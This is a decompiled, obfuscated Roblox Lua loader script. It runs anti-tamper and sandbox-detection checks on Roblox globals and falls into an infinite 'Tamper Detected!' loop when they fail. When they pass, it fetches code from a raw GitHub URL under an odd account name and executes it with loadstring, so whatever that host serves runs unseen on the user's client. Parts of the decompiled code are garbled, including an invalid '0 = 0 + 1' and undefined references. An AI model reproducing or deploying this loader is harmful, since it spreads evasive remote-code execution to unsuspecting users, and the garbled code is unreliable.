local Env = getfenv();
local h = {};
local v1 = {...};
local r1 = true;
local r2 = string.gmatch;
local function r3(...)
    error("Tamper Detected!");
    return; 
end;
local r4 = false;
local v2 = pcall(function(...)
    r4 = true;
    return; 
end);
local v3 = v2;
if v2 then
    v3 = r4;
end;
local v4 = 1;
local r5 = math.random;
local v5 = table.concat;
local function v6(...)
    while true do
        l1 = l2;
        l2 = l1;
        r3(); 
    end;
    return; 
end;
local v7 = table;
if v7 then
    I = table.unpack;
end;
local r6 = v7 or unpack;
local r7 = r5(3, 65);
local v8 = {
    pcall(function(...)
        return "ZJ4Ev3dnSuH1StL" / (6856787 - "KL9Qd7qkeBxVS0" ^ 12517237); 
    end)
};
local v9 = v8[2];
local r8 = tonumber(r2(tostring(v9), ":(%d*):")());
for B = 1, r7 do
    r9 = B;
    r10 = math.random(1, 100);
    r11 = r5(0, 255);
    r12 = r5(1, r10);
    r13 = r5(1, 2) == 1;
    r14 = v9.gsub(v9, ":(%d*):", ":" .. tostring(r5(0, 10000)) .. ":");
    P = {
        pcall(function(...)
            if r5(1, 2) == 1 or r9 == r7 then
                r1 = r1 and r8 == tonumber(r2(tostring(({
                    pcall(function(...)
                        return "40Bh30" / (5124372 - "JZqFZlJUDEoDf" ^ 1577975); 
                    end)
                })[2]), ":(%d*):")());
            end;
            if r13 then
                error(r14, 0);
            end;
            v1 = {};
            for w = 1, r10 do
                v1[w] = r5(0, 255); 
            end;
            v1[r12] = r11;
            return r6(v1); 
        end)
    };
    if r13 then
        r1 = r1 and (pcall(function(...)
            if r5(1, 2) == 1 or r9 == r7 then
                r1 = r1 and r8 == tonumber(r2(tostring(({
                    pcall(function(...)
                        return "40Bh30" / (5124372 - "JZqFZlJUDEoDf" ^ 1577975); 
                    end)
                })[2]), ":(%d*):")());
            end;
            if r13 then
                error(r14, 0);
            end;
            v1 = {};
            for w = 1, r10 do
                v1[w] = r5(0, 255); 
            end;
            v1[r12] = r11;
            return r6(v1); 
        end) == false and P[2] == r14);
    end; 
end;
r1 = r1 and 0 == 0;
if r1 then
    i = 10;
    r17 = math.floor;
    v8 = {};
    r18 = 0;
    h[i] = 2;
    r19 = {};
    v7 = 0;
    for m = 1, 256 do
        v8[m] = m; 
    end;
    v9 = #v8 == 0;
    m = table.remove(v8, math.random(1, #v8));
    r19[m] = string.char(m - 1);
    if #v8 == 0 then
        r20 = {};
        r23 = {};
        r16 = setmetatable({}, {
            ["__index"] = r23,
            ["__metatable"] = nil
        });
        r24 = false;
        I = {
            pcall(function(...)
                v5 = game;
                v2 = v5.GetService(v5, "RunService");
                v7 = Instance.new("Part");
                v7.Destroy(v7);
                v3 = workspace;
                v9 = CFrame.new(1, 2, 3);
                task.wait(.1);
                v3 = pcall(function(...)
                    v5 = game;
                    v3 = v5.GetService(v5, "HttpService");
                    return v3.GenerateGUID(v3, false); 
                end);
                J = {
                    game.ClassName == "DataModel",
                    workspace.ClassName == "Workspace",
                    typeof(Enum.Material.Plastic) == "EnumItem",
                    Enum.Material.Plastic.Value == 256,
                    typeof(game.Changed) == "RBXScriptSignal",
                    typeof(workspace.Changed) == "RBXScriptSignal",
                    v2.ClassName == "RunService",
                    typeof(v2.Heartbeat) == "RBXScriptSignal",
                    v2.IsClient(v2) ~= v2.IsServer(v2),
                    typeof(v7) == "Instance" and v7.ClassName == "Part",
                    v3.GetFullName(v3) == "Workspace",
                    v9.X == 1 and (v9.Y == 2 and v9.v9 == 3),
                    workspace.DistributedGameTime - workspace.DistributedGameTime > 0,
                    v3 and #R[2] == 36
                };
                z = ("__metatable")[2];
                P = ("__metatable")[1];
                for a, C in ipairs(J) do
                    if C then
                        0 = 0 + 1;
                    end; 
                end;
                if 0 < #J then
                    r24 = true;
                end;
                return; 
            end)
        };
        v2 = I[2];
        if not pcall(function(...)
            v5 = game;
            v2 = v5.GetService(v5, "RunService");
            v7 = Instance.new("Part");
            v7.Destroy(v7);
            v3 = workspace;
            v9 = CFrame.new(1, 2, 3);
            task.wait(.1);
            v3 = pcall(function(...)
                v5 = game;
                v3 = v5.GetService(v5, "HttpService");
                return v3.GenerateGUID(v3, false); 
            end);
            J = {
                game.ClassName == "DataModel",
                workspace.ClassName == "Workspace",
                typeof(Enum.Material.Plastic) == "EnumItem",
                Enum.Material.Plastic.Value == 256,
                typeof(game.Changed) == "RBXScriptSignal",
                typeof(workspace.Changed) == "RBXScriptSignal",
                v2.ClassName == "RunService",
                typeof(v2.Heartbeat) == "RBXScriptSignal",
                v2.IsClient(v2) ~= v2.IsServer(v2),
                typeof(v7) == "Instance" and v7.ClassName == "Part",
                v3.GetFullName(v3) == "Workspace",
                v9.X == 1 and (v9.Y == 2 and v9.v9 == 3),
                workspace.DistributedGameTime - workspace.DistributedGameTime > 0,
                v3 and #R[2] == 36
            };
            z = ("__metatable")[2];
            P = ("__metatable")[1];
            for a, C in ipairs(J) do
                if C then
                    0 = 0 + 1;
                end; 
            end;
            if 0 < #J then
                r24 = true;
            end;
            return; 
        end) then
            r24 = true;
        end;
        if r24 then
            task.delay(math.random(6, 7), function(...)
                return; 
            end);
            return;
        end;
        i = game;
        loadstring(i.HttpGet(i, "https://raw.githubusercontent.com/dthghsdh030-spec/fdspfksda/refs/heads/main/loader"))();
        return;
    end;
end;
return (function(...)
    while true do
        l1 = l2;
        l2 = l1;
        r3(); 
    end;
    return; 
end)();
